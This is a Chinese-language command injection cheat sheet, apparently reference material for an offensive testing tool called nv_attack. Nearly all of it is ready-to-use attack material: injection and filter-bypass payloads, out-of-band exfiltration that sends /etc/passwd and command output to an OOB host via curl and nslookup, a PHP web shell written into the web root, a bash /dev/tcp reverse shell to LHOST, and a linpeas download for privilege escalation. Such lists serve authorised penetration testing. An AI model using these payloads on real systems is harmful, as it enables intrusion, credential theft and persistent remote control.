# 命令注入（OS Command Injection）

## 1. 检测 payload
- `;id`、`|id`、`||id`、`&&id`、`$(id)`、`` `id` ``、`%0aid`、`; whoami`
- 时间盲：`;sleep 5`、`| ping -c 5 127.0.0.1`（Linux）；`& timeout /t 5`（Windows）
- 换行：`%0a id`；分号编码 `%3b id`
- Windows：`& whoami`、`&& ipconfig`、`| dir`

判据：响应出现 `uid=0(root)` / 用户名 / `Windows IP`；时间盲看响应延迟 ≥ 4s。

## 2. 上下文与绕过
| 场景 | 绕过 |
|---|---|
| 只允许字母数字 | `${IFS}` 代替空格：`;cat${IFS}/etc/passwd` |
| 空格过滤 | `$IFS$9`、`${IFS}`、`%09`、`<` 重定向 |
| 引号包裹 | `";id;"`、`';id;'` |
| 分号过滤 | `|id`、`&&id`、`%0a id` |
| 关键字过滤 | `c'a't /etc/passwd`、`/???/??t`、`i\d`、base64：`echo aWQ=|base64 -d|sh` |
| 命令名过滤 | `$0`、`/bin/sh -c id`、`wget OOB` |

## 3. 盲打（无回显）
- DNS 外带：`;curl http://$(id|base64 -w0).OOB/` 或 `;nslookup $(whoami).OOB`
- HTTP 外带：`;curl -d @/etc/passwd http://OOB/`
- 写文件到 web 目录：`;echo '<?php system($_GET[c]);?>' > /var/www/html/x.php`
- 时间盲自动化：ffuf 自定义延迟或用 `time` 对比 baseline。

## 4. 参数常见入口
- `ping`、`traceroute`、`nslookup`、`host`、`curl`、`wget`、`git clone`、`convert`（ImageMagick）、备份/导出、日志查看、文件解压（tar/zip 文件名注入）。

## 5. 二次利用
- 反弹 shell：`bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'`；本项目 `nv_attack tool=revshell --host LHOST --port LPORT`
- 持久化/读取凭据；下载 `linpeas.sh` 提权。

## 6. 判据与命令
- `curl -s "http://target/ping?ip=127.0.0.1;id"`
- 时间盲：`curl -s -o /dev/null -w '%{time_total}\n' "http://target/ping?ip=127.0.0.1;sleep 5"` 对比 baseline > 4s。
- 本项目：`nv_attack tool=fuzz args=["http://target/ping?ip=1","--param","ip","--json"]` 自动测 `;id|id|$(id)` 标记 `uid=\d+\(`。
